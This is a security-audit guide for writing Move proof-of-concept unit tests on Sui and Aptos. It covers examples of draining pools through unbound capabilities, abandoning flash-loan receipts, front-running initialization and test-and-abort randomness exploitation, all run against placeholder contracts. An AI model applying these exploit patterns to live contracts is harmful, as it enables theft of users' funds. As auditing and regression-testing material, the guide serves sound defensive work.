# Move PoC guide (Sui `test_scenario` / Aptos `#[test]`)

Use together with [../SKILL.md](../SKILL.md). Goal: every P0/P1 finding has a runnable Move unit test proving the **impact** (balance drained, Cap in someone else's hands, object owner changed, function permanently aborting), not just "the call did not error".

API names are based on the public test utilities of the Sui framework (as of MystenLabs/sui@4f46db79) and the Aptos framework (as of aptos-docs@07181b6c); versions differ, so go by the framework version pinned by the project.

## 0. General rules

- Put PoCs in the `tests/` directory, mark the module `#[test_only]`, and name the file `poc_<MOV-xx>_<short-description>.move`.
- Write the "vulnerability exists" version first: the attack path **succeeds** and asserts the damage; after the fix, change the same test to `#[expected_failure(abort_code = ...)]` and keep it as a regression test.
- Use test utilities only to **set up state** (mint test coins, set time); the **attack steps** must call only `public` / `entry` functions that are actually reachable in production code. A PoC that uses `*_for_testing` on the attack path is invalid (unless the issue itself is MOV-09, a leaked test function).
- Run:
  ```bash
  sui move test poc_                 # Sui: the positional argument is a name filter
  aptos move test --filter poc_      # Aptos
  ```

## 1. Sui: `test_scenario` skeleton

```move
#[test_only]
module pkg::poc_mov01;

use sui::test_scenario as ts;
use sui::coin;
use sui::sui::SUI;
use pkg::pool::{Self, Pool, AdminCap};

const ADMIN: address = @0xA;
const ALICE: address = @0xA11CE;
const ATTACKER: address = @0xBAD;

#[test]
fun poc_attacker_sets_fee_without_cap() {
    // tx1: publisher runs init (init_for_testing must be a #[test_only] wrapper)
    let mut s = ts::begin(ADMIN);
    pool::init_for_testing(s.ctx());

    // tx2: attacker takes the shared object and calls the privileged function directly
    s.next_tx(ATTACKER);
    let mut p = s.take_shared<Pool>();
    pool::set_fee(&mut p, 10_000);              // callable without a &AdminCap parameter → MOV-01
    assert!(pool::fee_bps(&p) == 10_000);       // assert the impact
    ts::return_shared(p);
    s.end();
}
```

Key points:
- Each `next_tx(addr)` starts a new transaction and switches `ctx.sender()`; only then can objects transferred out by the previous transaction be obtained with `take_from_sender` / `take_from_address` / `take_shared`.
- Taken objects must be `return_shared` / `return_to_sender` / `return_to_address`ed or consumed, otherwise the test does not compile.
- Test coins: `coin::mint_for_testing<SUI>(1_000, s.ctx())`; burn: `coin::burn_for_testing(c)`.
- Check ownership changes: `ts::has_most_recent_for_address<AdminCap>(ATTACKER)`.

### 1.1 Cap not bound to object (MOV-04)

```move
#[test]
fun poc_cap_for_pool_a_drains_pool_b() {
    let mut s = ts::begin(ALICE);
    pool::create_pool(coin::mint_for_testing<SUI>(1_000_000, s.ctx()), s.ctx()); // Alice's pool + PoolCap to Alice
    s.next_tx(ATTACKER);
    let alice_pool_id = ts::most_recent_id_shared<Pool>().destroy_some();        // record Alice's pool ID
    pool::create_pool(coin::mint_for_testing<SUI>(1, s.ctx()), s.ctx());         // attacker's own pool + PoolCap
    s.next_tx(ATTACKER);
    let cap = s.take_from_sender<pool::PoolCap>();
    let mut victim = s.take_shared_by_id<Pool>(alice_pool_id);
    let stolen = pool::withdraw(&cap, &mut victim, 1_000_000, s.ctx());
    assert!(stolen.value() == 1_000_000);
    transfer::public_transfer(stolen, ATTACKER);
    ts::return_shared(victim);
    s.return_to_sender(cap);
    s.end();
}
```

### 1.2 Flash-loan receipt (MOV-29)

- **Receipt has `drop`**: the PoC holds as soon as "borrow and never repay" compiles:
  ```move
  let (loan, receipt) = pool::flash_borrow(&mut p, 1_000_000, s.ctx());
  let _ = receipt;                                  // compiles only if Receipt has drop
  transfer::public_transfer(loan, ATTACKER);
  ```
- **Receipt not bound to pool/coin type**: borrow from pool A, repay at pool B (or with `Coin<FAKE>`), assert A's reserves decreased.
- After the fix: `let _ = receipt;` no longer compiles; cross-pool repayment should be `#[expected_failure(abort_code = pkg::pool::ERepay)]`.

### 1.3 Version gating (MOV-46)

Two versions cannot be published at once in the same test package, so demonstrate it with "the old logic function is still present and does not check the version":

1. Set up `Pool { version: 2 }` (simulating post-migration);
2. Call an old entry point kept in the new code (or one that existed before the upgrade and only had its body changed) that does not `assert!(p.version == VERSION)`;
3. Assert the state was modified by the old logic.

Real verification requires `sui client publish` → `sui client upgrade` on devnet/localnet, then `sui client call` with the old package ID, proving the old version can still modify the shared object.

### 1.4 Time (MOV-40)

```move
use sui::clock;
let mut c = clock::create_for_testing(s.ctx());
c.set_for_testing(1_000_000);          // milliseconds
// ... call the deadline-dependent function; then c.increment_for_testing(86_400_000)
clock::destroy_for_testing(c);
```

Contrast: `ctx.epoch_timestamp_ms()` is constant within an epoch; if the code under test uses it for deadlines, advancing the Clock before `ts::later_epoch` does not change the outcome.

### 1.5 Randomness (MOV-37, MOV-39)

```move
use sui::random::{Self, Random};
let mut s = ts::begin(@0x0);                     // Random must be created by @0x0
random::create_for_testing(s.ctx());
s.next_tx(@0x0);
let mut r = s.take_shared<Random>();
r.update_randomness_state_for_testing(0, x"1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F1F", s.ctx());
s.next_tx(ATTACKER);
// call the entry function under test (tests can call private entry directly)
```

- test-and-abort: if the function under test is `public` and returns/exposes the result, write a `#[test_only]` attacker module that does "call → check result → `abort` if unsatisfied"; if it compiles, composability is proven (after the fix to a private `entry` it fails to compile).
- undergasing: measure the gas of both branches separately (`sui move test --statistics` or compare `gasUsed` in a localnet dry-run) and report the difference.

## 2. Aptos: `#[test]` injects arbitrary signers

The test attribute can bind any address as a `&signer` — this is not "forging a signature" but proving the **contract** does not check the caller's identity.

```move
#[test_only]
module pkg::poc_mov01 {
    use std::signer;
    use aptos_framework::account;
    use aptos_framework::timestamp;
    use pkg::vault;

    #[test(fx = @aptos_framework, admin = @pkg, attacker = @0xBAD)]
    fun poc_attacker_sets_fee(fx: &signer, admin: &signer, attacker: &signer) {
        timestamp::set_time_has_started_for_testing(fx);
        account::create_account_for_test(signer::address_of(admin));
        account::create_account_for_test(signer::address_of(attacker));
        vault::initialize(admin);
        vault::set_fee(attacker, 10_000);           // any signer can change it → MOV-01
        assert!(vault::fee_bps() == 10_000, 0);
    }

    #[test(attacker = @0xBAD)]
    fun poc_initialize_frontrun(attacker: &signer) {
        vault::initialize(attacker);                // a non-publisher can initialize → MOV-15
        assert!(vault::admin() == signer::address_of(attacker), 0);
    }
}
```

### 2.1 Test FA (MOV-13, MOV-30, MOV-31)

```move
use std::option;
use std::string::utf8;
use aptos_framework::object;
use aptos_framework::fungible_asset;
use aptos_framework::primary_fungible_store;

fun make_fa(creator: &signer): (object::Object<fungible_asset::Metadata>, fungible_asset::MintRef) {
    let ctor = object::create_named_object(creator, b"TEST");
    primary_fungible_store::create_primary_store_enabled_fungible_asset(
        &ctor, option::none(), utf8(b"Test"), utf8(b"TST"), 8, utf8(b""), utf8(b""),
    );
    (object::object_from_constructor_ref(&ctor), fungible_asset::generate_mint_ref(&ctor))
}
// mint: primary_fungible_store::deposit(addr, fungible_asset::mint(&mint_ref, 1_000));
```

- **Object owner not verified**: Alice creates a position object; the attacker passes Alice's `Object<Position>` with their own signer; assert the attacker obtains the proceeds or Alice's position is modified.
- **dispatchable hook**: write a test asset in `tests/` that registers `deposit`/`withdraw` hooks (the hook deducts 1% or simply `abort`s), run it through the protocol's deposit → withdraw / liquidation path, and assert that accounting diverges from the actual balance or a critical path is blocked.

### 2.2 Attacker module (MOV-08, MOV-32, MOV-38)

```move
#[test_only]
module attacker::exploit {
    use std::signer;
    use pkg::lottery;

    public fun try_until_win(a: &signer) {
        lottery::play(a);                                   // if play is public, the attacker module can compose it
        assert!(lottery::is_winner(signer::address_of(a)), 1); // abort if not won, whole tx rolls back → free retries
    }
}
```

- Assign an address to `attacker` in `[dev-addresses]` of `Move.toml`.
- If `play` has been fixed to `#[randomness] entry fun` (not public), this module **does not compile** — stating "PoC fails to compile after the fix" in the report counts as verification.
- Randomness tests must first initialize the framework randomness module (e.g. `aptos_framework::randomness::initialize_for_testing(fx)`; the name depends on the framework version).
- Function-value reentrancy (MOV-32): pass a closure from the attacker module that, in the callback, calls another `public` function of the module under test, or uses `std::mem::swap` to replace the `&mut FungibleAsset`; assert the module under test's accounting is wrong afterwards.

## 3. Assertion checklist

| Vulnerability type | Assertion |
|---|---|
| Missing authorization / Cap not bound | Attacker call succeeds + target state changed (fee rate, owner, balance) |
| Funds | Balance delta of attacker and victim before vs after the attack (`coin::value` / `primary_fungible_store::balance`) |
| Cap / Ref leak | `ts::has_most_recent_for_address<Cap>(ATTACKER)`; on Aptos, complete a transfer/mint with the leaked Ref |
| DoS | After the attack steps, a normal user's call is `#[expected_failure]` (and explain why it cannot recover) |
| Randomness | Attacker module compiles + win rate over many runs significantly above the design value |
| Upgrade | Calling with the old package ID on localnet still succeeds (attach commands and transaction digests) |

## 4. Report attachments

- Test file path, test function name, and full output of `sui move test <name>` / `aptos move test --filter <name>`.
- Fix patch + the same test's failure/`expected_failure` result after the fix.
- For items needing on-chain verification (upgrades, sponsored transactions), attach localnet/devnet commands and transaction digests.
